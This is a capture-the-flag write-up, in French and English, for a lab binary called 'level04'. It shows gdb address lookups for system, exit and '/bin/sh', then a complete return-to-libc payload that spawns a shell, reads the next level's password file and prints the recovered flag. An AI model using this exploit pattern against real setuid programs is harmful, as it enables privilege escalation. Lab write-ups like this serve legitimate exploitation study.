
env - gdb ./level04 -ex "unset env LINES" -ex "unset env COLUMNS" -ex "set follow-fork-mode child"
env -i PWD=$PWD /home/users/level04/level04

DANS GDB:

set follow-fork-mode child




On va creer notre payload en assembleur.
Avec des instructions propre afin de pouvoir cat le fichier pass.
Et on rajoutera les nospleds et le payload a la fin !


Pour compiler notre assembleur
```
gcc -m32 -nostdlib /tmp/script.s -o /tmp/payload.o
objcopy -O binary --only-section=.text /tmp/payload.o /tmp/payload.bin
```


En theorie ce serait ca 

```
(cat /tmp/payload.bin; cat) | env -i PWD=$PWD /home/users/level04/level04
```



## Fuck this shit were doing a RETtoLibc

We need system, bin sh, and exit for fun.

(gdb) info function system
0xf7e6aed0  system

(gdb) info function exit
0xf7e5eb70  exit

info proc mapping

Mapped address spaces:

	Start Addr   End Addr       Size     Offset objfile
	 0x8048000  0x8049000     0x1000        0x0 /home/users/level04/level04
	 0x8049000  0x804a000     0x1000        0x0 /home/users/level04/level04
	 0x804a000  0x804b000     0x1000     0x1000 /home/users/level04/level04
	0xf7e2b000 0xf7e2c000     0x1000        0x0 
	0xf7e2c000 0xf7fcc000   0x1a0000        0x0 /lib32/libc-2.15.so
	0xf7fcc000 0xf7fcd000     0x1000   0x1a0000 /lib32/libc-2.15.so
	0xf7fcd000 0xf7fcf000     0x2000   0x1a0000 /lib32/libc-2.15.so
	0xf7fcf000 0xf7fd0000     0x1000   0x1a2000 /lib32/libc-2.15.so


find 0xf7e2c000, 0xf7fcc000, "/bin/sh"
0xf7f897ec

UNE RET TO LIB ATTAQUE CA EXECUTE SYSTEM()
LES DEUX ADDRESSES APRES CEST LES ARGUMENTS DU COUP
YOUPI

```
(python -c 'print "A" * 156 + "\xd0\xae\xe6\xf7" + "\x70\xeb\xe5\xf7" + "\xec\x97\xf8\xf7"'; cat) | ./level04

cat /home/users/level05/.pass

FLAG:
`3v8QLcN5SAhPaZZfEasfmXdwyR59ktDEMAwHF3aN`

